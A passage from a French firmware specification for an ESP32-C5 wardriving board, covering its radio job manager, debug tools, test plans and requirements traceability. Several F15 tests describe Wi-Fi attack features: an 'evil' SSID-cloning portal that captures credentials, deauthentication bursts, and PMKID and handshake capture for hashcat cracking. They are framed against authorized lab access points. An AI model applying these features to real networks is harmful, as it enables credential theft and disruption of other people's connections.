**Points d'attention.** La règle d'or : **aucun composant hors `radio_task` n'appelle `esp_wifi_set_mode` ni ne démarre un SoftAP**. C'est ce qui rend l'ensemble sûr et extensible. Un `run()` qui ne sonde jamais `radio_should_stop()` tiendrait la radio pour toujours : tout travail long doit la sonder (ou être borné par `max_s`). Le retour en STA est **centralisé** dans `run_job()` après acquisition : même un travail qui échoue rend une radio propre ; si le scan ne se gare pas, aucun changement de mode n'est tenté. Les paramètres d'un travail doivent avoir une durée de vie limitée à la soumission : `radio_submit()` en prend immédiatement une copie de `arg_size` octets. Ne jamais `esp_wifi_deinit()` entre travaux (voir le choix en F2 : garder l'init est plus stable ; `deinit` seulement comme levier mémoire ponctuel). La file de travaux est courte (`QDEPTH`) et FIFO ; si tu as besoin qu'un `resume` vide la file, ajoute un `radio_clear_queue()`. Une priorité entre travaux (OTA avant portail) est une extension : un champ `prio` et une insertion triée dans la file.

**Logs.** I : travail acquis / terminé (nom, résultat) ; SoftAP (SSID, URL) ; tentative STA et résultat. W : file pleine, authentification HTTP refusée. E : `scan_task` pas garée dans le délai ou mode Wi-Fi refusé, avec annulation du travail. L'état part aussi sur `ack` / `status`.

**Debug.** Vérifier le portail : rejoindre le SoftAP, la fenêtre doit s'ouvrir ; sinon `http://192.168.4.1/` à la main et `esp_log_level_set("httpd_uri", ESP_LOG_DEBUG)`. `mosquitto_sub` sur `ecole/esp32c5-01/#` montre les commandes relayées par la page et les `ack` d'état des travaux. Pour voir la sérialisation, soumettre `evil` puis `pause` et suivre les logs `radio`.

**RAM.** `radio_task` 4 Ko de pile. Pendant un travail, sa consommation s'ajoute : portail (HTTP ≈ 4 Ko + connexions, netif AP + DHCP, tâche DNS 3 Ko). Grâce à l'exclusivité, le pic = scan + **un** travail, jamais plus. **À mesurer** avec `diag_print_mem("job")` à l'acquisition ; sans PSRAM, le travail le plus lourd peut imposer de réduire `WIFI_MAX` / `BLE_MAX`. Vérifier que le minimum de RAM revient à son niveau après chaque travail (F15-T7).

**Tests**

| ID | Type | Procédure | Critère d'acceptation |
| --- | --- | --- | --- |
| F15-T1 | Intégration | Travail factice (attend 5 s) soumis 20 fois, scans en cours. | `scan_task` se gare puis reprend à chaque fois ; aucun watchdog ; identifiants de session continus. |
| F15-T2 | Intégration | Comparer les paramètres de scan avant et après un travail. | Mêmes passes et intervalle ; aucune session perdue ; radio revenue en STA (vérifié par un scan réussi). |
| F15-T3 | Système | `evil` avec un SSID de test, rejoindre le SoftAP depuis un téléphone. | SSID cloné visible, page de connexion servie, scan suspendu ; identifiants de test remontés sur `ack`. |
| F15-T4 | Système | `evil` avec `dur:60`, ne rien faire. | Retour au scan ≈ 60 s après la dernière requête HTTP ; SoftAP éteint ; scans repris. |
| F15-T5 | Système | `sta` vers un réseau à toi (bon puis mauvais mot de passe). | IP obtenue dans le premier cas, échec propre dans le second ; 4G et scan intacts après le travail. |
| F15-T6 | Intégration | `evil` puis `pause` soumis coup sur coup. | Sérialisés : le portail tient sa durée, puis `pause` s'exécute ; jamais deux modes radio en même temps (logs). |
| F15-T7 | Endurance | 20 cycles scan → travail → scan (portail et sta alternés). | Minimum de RAM stable à 2 Ko près entre le 1er et le 20e retour ; aucun redémarrage. |
| F15-T8 | Robustesse | `evil` demandé pendant une session de scan. | Le travail attend la fin de la session (F15-03) avant d'ouvrir le SoftAP ; session complète. |
| F15-T9 | Inspection | `grep -rn esp_wifi_set_mode components/ main/`. | Seul `radio.c` l'appelle après l'initialisation de `scanners/wifi_scan.c` (la règle d'or de F15-01). |
| F15-T11 | Système | `deauth` vers un point d'accès et un client de test autorisés. | Client déconnecté pendant les rafales ; durée bornée ; scan repris ; erreurs TX et ack vérifiés. |
| F15-T12 | Intégration | Soumettre coup sur coup deux travaux du même type avec des paramètres différents (SSID A/B pour `evil` ou `sta`, cibles pour `deauth`). | Chaque travail utilise ses paramètres d'origine, dans l'ordre FIFO ; aucun écrasement par la seconde soumission. |
| F15-T13 | Robustesse | Test instrumenté : empêcher `scan_task` de se garer pendant plus de `SESSION_MAX_MS + 5 s`, tout en nourrissant le TWDT. | Travail annulé avec `ESP_ERR_TIMEOUT`, aucun changement de mode, état publié sur `ack`, scan récupéré ensuite. |
| F15-T14 | Système | `pmkid` vers TestLabAP puis vers un AP de laboratoire annonçant le KDE PMKID. | TestLabAP (Hostapd 2.11, WPA-PSK) : association sur le bon BSSID/canal, sniffer activé puis coupé, `ESP_ERR_NOT_FOUND` après `dur`, aucune deauth, aucun ack `handshake`, radio rendue en STA. AP compatible : ack `pmkid` portant `WPA*01*`, hash accepté par `hashcat -m 22000` ; aucun ack `handshake`. |
| F15-T15 | Système | `handshake` vers TestLabAP avec un client de test autorisé. | Ack `cmd:"handshake"` portant BSSID, `sta` et hash `WPA*02*`, affiché et copiable dans la JobConsole ; aucun ack `cmd:"pmkid"` ; durée bornée ; scan repris. La validation Hashcat est un critère séparé, à faire tant qu'aucun résultat n'est fourni. |

## Annexe A — Récapitulatif des options et outils de debug

**Commandes `idf.py`**

| Commande | Ce qu'elle montre | Quand |
| --- | --- | --- |
| `idf.py -B build-debug -v build` | Commandes de compilation complètes | Erreur de build incompréhensible, option non prise en compte |
| `idf.py size` / `size-components` | RAM et flash statiques, total et par composant | Après chaque fonctionnalité (référence F0-T4) |
| `idf.py partition-table` | Offsets réels des partitions | Avant de lire la NVS ou le core dump |
| `idf.py monitor --timestamps` | Log horodaté par le PC | Mesures de durée, test de 24 h |
| `idf.py monitor --print-filter "cellular:D gps:I *:W"` | Filtrage par TAG et niveau côté PC | Isoler un composant sans recompiler |
| Ctrl+T puis Ctrl+L (dans le moniteur) | Enregistrement du log dans un fichier | Test long, log à joindre au rapport |
| Ctrl+T puis Ctrl+R | Reset de la carte depuis le moniteur | Rejouer un démarrage |
| `idf.py coredump-info` / `coredump-debug` | Dernier plantage : tâche, registres, pile ; session GDB | Après tout reset `PANIC` ou `TASK_WDT` |
| `idf.py openocd` puis `idf.py gdb` | Débogage pas à pas par l'USB-JTAG intégré | Bug reproductible, inspection de variables |
| `riscv32-esp-elf-addr2line -pfiaC -e build/projet_esp32c5.elf 0x…` | Fichier et ligne d'une adresse | Pile d'appels copiée d'un log sans moniteur |

**Options `menuconfig` utiles au debug** (dans `sdkconfig.debug` sauf mention)

| Option | Effet | Coût |
| --- | --- | --- |
| `CONFIG_LOG_DEFAULT_LEVEL_DEBUG` | Logs D actifs par défaut | Flash, temps console |
| `CONFIG_LOG_TIMESTAMP_SOURCE_SYSTEM` | Heure réelle dans les logs (après F6) | Aucun |
| `CONFIG_COMPILER_OPTIMIZATION_DEBUG` (`-Og`) | Variables visibles sous GDB | Code plus gros et plus lent |
| `CONFIG_COMPILER_STACK_CHECK_MODE_STRONG` | Détection des dépassements de tampon sur la pile | Quelques % de CPU |
| `CONFIG_FREERTOS_CHECK_STACKOVERFLOW_CANARY` | Panic explicite en cas de débordement de pile | Négligeable (garder aussi en release) |
| `CONFIG_FREERTOS_USE_TRACE_FACILITY`, `CONFIG_FREERTOS_GENERATE_RUN_TIME_STATS` | Tableau des tâches et part de CPU (F2) | Quelques centaines d'octets |
| `CONFIG_HEAP_POISONING_COMPREHENSIVE` | Détecte écritures hors bloc et usage après libération | Allocations plus lentes et plus grosses |
| `CONFIG_HEAP_TRACING_STANDALONE` | Recherche de fuite (F2-06) | Quelques Ko, ralentissement |
| `CONFIG_LWIP_PPP_DEBUG_ON` | Traces PPP (négociation LCP / IPCP) | Logs très bavards |
| `CONFIG_BT_NIMBLE_LOG_LEVEL` | Traces de l'hôte NimBLE | Logs |
| `CONFIG_ESP_SYSTEM_PANIC_GDBSTUB` | Panic → session GDB sur le port série au lieu du reset | Bloque la carte jusqu'à intervention |
| `CONFIG_ESP_COREDUMP_ENABLE_TO_FLASH` (commun) | Core dump conservé après reset | 64 Ko de flash |

**Niveaux de log par composant à l'exécution** : `esp_log_level_set("<tag>", ESP_LOG_DEBUG)` avec les TAG du firmware (`main`, `diag`, `cellular`, `gps`, `wifi_scan`, `ble_scan`, `session`, `cloud`, `cmd`, `sup`) ou ceux d'ESP-IDF (`esp-modem`, `mqtt_client`, `wifi`, `esp-tls`). Un niveau ne peut dépasser `CONFIG_LOG_MAXIMUM_LEVEL` fixé à la compilation.

**Fonctions de diagnostic du firmware**

| Fonction | Section | Sortie |
| --- | --- | --- |
| `diag_print_boot_info()` | F1 | Version, date de build, révision de puce, cause du reset, numéro de démarrage |
| `diag_print_mem(where)` | F2 | RAM interne libre / minimum / plus gros bloc / fragmentation, PSRAM |
| `diag_print_stack(name, h)` | F2 | Pile jamais utilisée d'une tâche |
| `diag_print_tasks()` | F2 | État, priorité, pile et CPU de chaque tâche |
| `heap_caps_print_heap_info(MALLOC_CAP_INTERNAL)` | F2 | Détail du tas par région |
| `heap_caps_check_integrity_all(true)` | F2 | Vérifie la cohérence du tas |
| `cellular_at("AT+CSQ", …)` | F5 | Commande AT manuelle pendant PPP |
| Commande MQTT `status` | F13, F14 | État complet à distance |

**Outils côté PC**

| Outil | Usage |
| --- | --- |
| `mosquitto_sub -h <broker> -t 'ecole/esp32c5-01/#' -v` | Tout ce que publie la carte |
| `mosquitto_pub -h <broker> -t ecole/esp32c5-01/cmd -m '{"cmd":"status"}'` | Envoyer une commande |
| MQTT Explorer | Arbre des topics, messages retenus, historique |
| `jq` | Extraire des champs des sessions reçues (identifiants, doublons) |
| Terminal série sur le modem seul | Séparer problème de modem et problème de firmware |
| Application « analyseur Wi-Fi » / « scanner BLE » sur téléphone | Référence pour F8 et F9 |
| `tools/analyse_log.py` | Analyse du test de 24 h (F14) |
| `parttool.py`, `nvs_tool.py` | Lire et décoder la NVS |

**Symptôme → première vérification**

| Symptôme | À regarder d'abord |
| --- | --- |
| Redémarrage en boucle dès le démarrage | Cause du reset (F1) ; `BROWNOUT` → alimentation ; `PANIC` → `coredump-info` |
| `reset TASK_WDT` | Tâche citée dans le log du watchdog ; attente non découpée (F10, F4, F12) |
| `Stack canary watchpoint triggered` | `diag_print_stack()` de la tâche ; augmenter la pile de 1 Ko et chercher les gros tableaux locaux |
| Modem muet au démarrage | Câblage TX/RX croisé, débit, modem resté en CMUX (F4-05) |
| IP jamais obtenue | `AT+CEREG?`, APN, carte SIM, `CONFIG_LWIP_PPP_DEBUG_ON` |
| Réponses AT mélangées | Appel `esp_modem_*` qui contourne `cellular_at()` (F5) |
| Pas de fix | Ciel visible ? premier fix à froid ; réponse brute en D (F7) |
| 5 GHz absent du scan | Mode de bande et code pays (F8) |
| Aucun appareil BLE | Hôte NimBLE synchronisé (log « prêt ») ; `rc` de `ble_gap_disc()` |
| MQTT ne se connecte pas | Type d'erreur : DNS, TCP, TLS ou refus du broker (code) (F11) |
| `offline` alors que la carte tourne | Keepalive non respecté : `cloud_task` ou tâche MQTT bloquée ; même `client_id` sur deux cartes |
| Sessions manquantes côté serveur | W « file pleine » ; compteurs `lost` / `fail` de `status` (F12) |
| Minimum de RAM qui baisse | Heap tracing sur une session (F2-06) ; `cJSON_Delete()` oublié |
| Plus gros bloc qui baisse, libre stable | Fragmentation : allocations de tailles variables répétées ; préférer des tampons statiques |

## Annexe B — Matrice de traçabilité exigences / tests

**Exigences générales → fonctionnalités → tests**

| Exigence générale | Réalisée par | Prouvée par |
| --- | --- | --- |
| G-01 Session toutes les `SCAN_INTERVAL_S` (60 à 3600 s, ou continu) | F10, F13 | F10-T1, F10-T5, F13-T3 |
| G-02 Contenu d'une session, export WiGLE | F7, F8, F9, F10, F12 | F8-T1, F9-T1, F10-T8, F12-T1, F12-T4 |
| G-03 File hors ligne | F12, F4 | F12-T5, F12-T6, F12-T7, F4-T5 |
| G-04 Récupération sans intervention | F3, F4, F11, F14 | F4-T1, F4-T2, F4-T3, F11-T3, F14-T7 |
| G-05 Pas de redémarrage inexpliqué, RAM stable 24 h | F2, F14 | F2-T5, F4-T4, F14-T6 |
| G-06 Commandes du serveur | F13, F14, F15 | F13-T1, F13-T2, F14-T3, F15-T3 |
| G-07 Journalisation par TAG | F1, toutes | F1-T3, F1-T4, relecture (I) |
| G-08 TLS (PEUT) | F11 | F11-T5 |

**Couverture par fonctionnalité**

U = unitaire, I = intégration, S = système, R = robustesse, E = endurance, In = inspection, A = analyse.

| Section | Exigences | Tests | Types | Jalon | Validé le |
| --- | --- | --- | --- | --- | --- |
| Options de compilation C | — | C-T1 à T4 | In × 2, A × 2 | J1 |  |
| F0 Squelette | F0-01 à 04 | F0-T1 à T4 | I, S, In, A | J1 |  |
| F1 Journalisation | F1-01 à 05 | F1-T1 à T4 | S, R, I, In | J1 |  |
| F2 RAM | F2-01 à 06 | F2-T1 à T5 | S, R × 2, A, E | J1 |  |
| F3 Liaison modem | F3-01 à 05 | F3-T1 à T5 | S, I, R × 2, A | J1 |  |
| F4 Reconnexion | F4-01 à 06 | F4-T1 à T5 | R × 4, E | J2 |  |
| F5 Commandes AT | F5-01 à 05 | F5-T1 à T4 | I, R × 2, U | J2 |  |
| F6 Heure | F6-01 à 05 | F6-T1 à T4 | S, R, I, U | J2 |  |
| F7 GNSS | F7-01 à 06 | F7-T1 à T5 | U, S × 2, I, R | J3 |  |
| F8 Wi-Fi | F8-01 à 08 | F8-T1 à T7 | S × 2, A × 2, E, I, In | J3 |  |
| F9 BLE | F9-01 à 07 | F9-T1 à T6 | S, A, I × 3, R | J3 |  |
| F10 Session | F10-01 à 10 | F10-T1 à T9 | S × 2, I × 3, R × 2, A, E | J3 |  |
| F11 MQTT | F11-01 à 07 | F11-T1 à T6 | S × 2, R, I × 2, E | J4 |  |
| F12 Export WiGLE | F12-01 à 10 | F12-T1 à T8 | U × 3, S × 2, R × 2, E | J4 |  |
| F13 Commandes | F13-01 à 07 | F13-T1 à T6 | S, R × 3, I, In | J4 |  |
| F14 Supervision | F14-01 à 07 | F14-T1 à T7 | R × 4, S, E × 2 | J5 |  |
| F15 Radio et travaux | F15-01 à 14 | F15-T1 à T9, T11 à T15 | I × 4, S × 6, E, R × 2, In | J5 |  |
| **Total** | **110** | **100** | U 6, I 19, S 23, R 27, E 9, In 7, A 9 |  |  |

**Jalons**

| Jalon | Contenu | Preuve à conserver |
| --- | --- | --- |
| J1 — Socle | Options de compilation, projet, logs, RAM, IP par PPP | Log de démarrage (version, reset, IP, RAM) ; `idf.py size` ; 5 plus grosses trames de pile |
| J2 — Liaison fiable | Reconnexion, AT partagées, heure | Log d'une coupure d'antenne et de la reprise |
| J3 — Session complète | GNSS, Wi-Fi et BLE en capture maximale, `scan_task` | Capture de 20 sessions consécutives ; trajet à pied (F10-T8) |
| J4 — Bout en bout | MQTT, export WiGLE, file, commandes | `wardrive.csv` téléversé et traité par WiGLE ; échange `status` / `ack` |
| J5 — Recette | Watchdog, état, gestionnaire de radio et portail (F15), endurance | Log de 24 h en release et sortie de `analyse_log.py` ; F15-T7 (20 cycles scan → travail → scan) ; `grep` de F15-T9 |

**Règles de validation**

- Une fonctionnalité est validée quand tous ses tests passent sur le build debug et que ses exigences DOIT sont couvertes ; une exigence DEVRAIT non tenue est notée avec sa raison, une exigence PEUT peut rester ouverte.
- Un test passé est daté dans la colonne « Validé le », avec le hash du commit (`git rev-parse --short HEAD`) dans le journal de bord.
- Non-régression avant chaque jalon : rejouer F0-T1, F3-T1, F10-T2, F12-T3 et F13-T1. Ils prennent moins de 30 min.
- La recette finale (J5) se fait sur le build release : F15-T7, puis F14-T6 et F14-T7. Tout redémarrage ou toute ligne E non expliquée renvoie à la fonctionnalité concernée, puis on rejoue J5 en entier.
